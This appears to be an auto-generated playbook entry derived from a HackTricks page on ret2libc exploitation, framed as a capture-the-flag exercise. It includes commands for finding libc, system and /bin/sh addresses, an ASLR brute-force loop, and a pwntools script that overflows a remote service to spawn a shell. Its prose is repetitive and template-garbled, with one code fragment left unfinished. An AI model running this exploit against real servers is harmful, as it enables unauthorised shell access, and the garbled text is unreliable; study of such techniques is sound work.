# Ret2lib

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8C5530438D6CB49D`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/ret2lib/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2lib/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

The essence of Ret2Libc is to redirect the execution flow of a vulnerable program to a function within a shared library (e.g., system, execve, strcpy) instead of executing attacker-supplied shellcode on the stack. The attacker crafts a payload that modifies the return address on the stack to point to the desired library function, while also arranging for any necessary arguments to be correctly set up according to the calling convention.

## Concept

The essence of Ret2Libc is to redirect the execution flow of a vulnerable program to a function within a shared library (e.g., system, execve, strcpy) instead of executing attacker-supplied shellcode on the stack. The attacker crafts a payload that modifies the return address on the stack to point to the desired library function, while also arranging for any necessary arguments to be correctly set up according to the calling convention.

## Objective

Reproduce the documented solution for Ret2lib and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding the addresses
- Finding the addresses (command 2)
- Finding the addresses (command 3)
- Using gdb-peda / GEF

## Tools

python, pwntools, gdb, strings, file

## Phases

### analysis: Finding the addresses

Supposing that the libc used is the one from current machine you can find where it'll be loaded in memory with: {% code overflow="wrap" %} If you want to check if the ASLR is changing the address of libc you can do: Knowing the libc used it's also possible to find the offset to the system function with: Knowing the libc used it's also possible to find the offset to the string /bin/sh function with:

```bash
ldd /path/to/executable | grep libc.so.6 #Address (if ASLR, then this change every time)
```

### analysis: Finding the addresses (command 2)

Supposing that the libc used is the one from current machine you can find where it'll be loaded in memory with: {% code overflow="wrap" %} If you want to check if the ASLR is changing the address of libc you can do: Knowing the libc used it's also possible to find the offset to the system function with: Knowing the libc used it's also possible to find the offset to the string /bin/sh function with:

```bash
for i in `seq 0 20`; do ldd ./ | grep libc; done
```

### analysis: Finding the addresses (command 3)

Supposing that the libc used is the one from current machine you can find where it'll be loaded in memory with: {% code overflow="wrap" %} If you want to check if the ASLR is changing the address of libc you can do: Knowing the libc used it's also possible to find the offset to the system function with: Knowing the libc used it's also possible to find the offset to the string /bin/sh function with:

```bash
readelf -s /lib/i386-linux-gnu/libc.so.6 | grep system
```

### analysis: Using gdb-peda / GEF

Knowing the libc used, It's also possible to use Peda or GEF to get address of system function, of exit function and of the string /bin/sh :

```bash
p system
p exit
find "/bin/sh"
```

### exploitation: Bypassing ASLR in 32 bits

These brute-forcing attacks are only useful for 32bit systems. If the exploit is local, you can try to brute-force the base address of libc (useful for 32bit systems): If attacking a remote server, you could try to burte-force the address of the libc function usleep, passing as argument 10 (for example). If at some point the server takes 10s extra to respond, you found the address of this function.

```python
for off in range(0xb7000000, 0xb8000000, 0x1000):
```

### analysis: x86 Ret2lib Code Example

In this example ASLR brute-force is integrated in the code and the vulnerable binary is loated in a remote server:

```python
from pwn import *

c = remote('{target_ip}',20002)
c.recvline()

for off in range(0xb7000000, 0xb8000000, 0x1000):
    p = ""
    p += p32(off + 0x0003cb20) #system
    p += "CCCC" #GARBAGE, could be address of exit()
    p += p32(off + 0x001388da) #/bin/sh
    payload = 'A'*0x20010 + p
    c.send(payload)
    c.interactive()
```

### analysis: Using gdb-peda / GEF

Knowing the libc used, It's also possible to use Peda or GEF to get address of system function, of exit function and of the string /bin/sh :

**Expected:** p system
p exit
find "/bin/sh"

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/ret2lib/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2lib/README.md
- Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/reversing-and-exploiting/linux-exploiting-basic-esp/stack-overflow/ret2lib/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
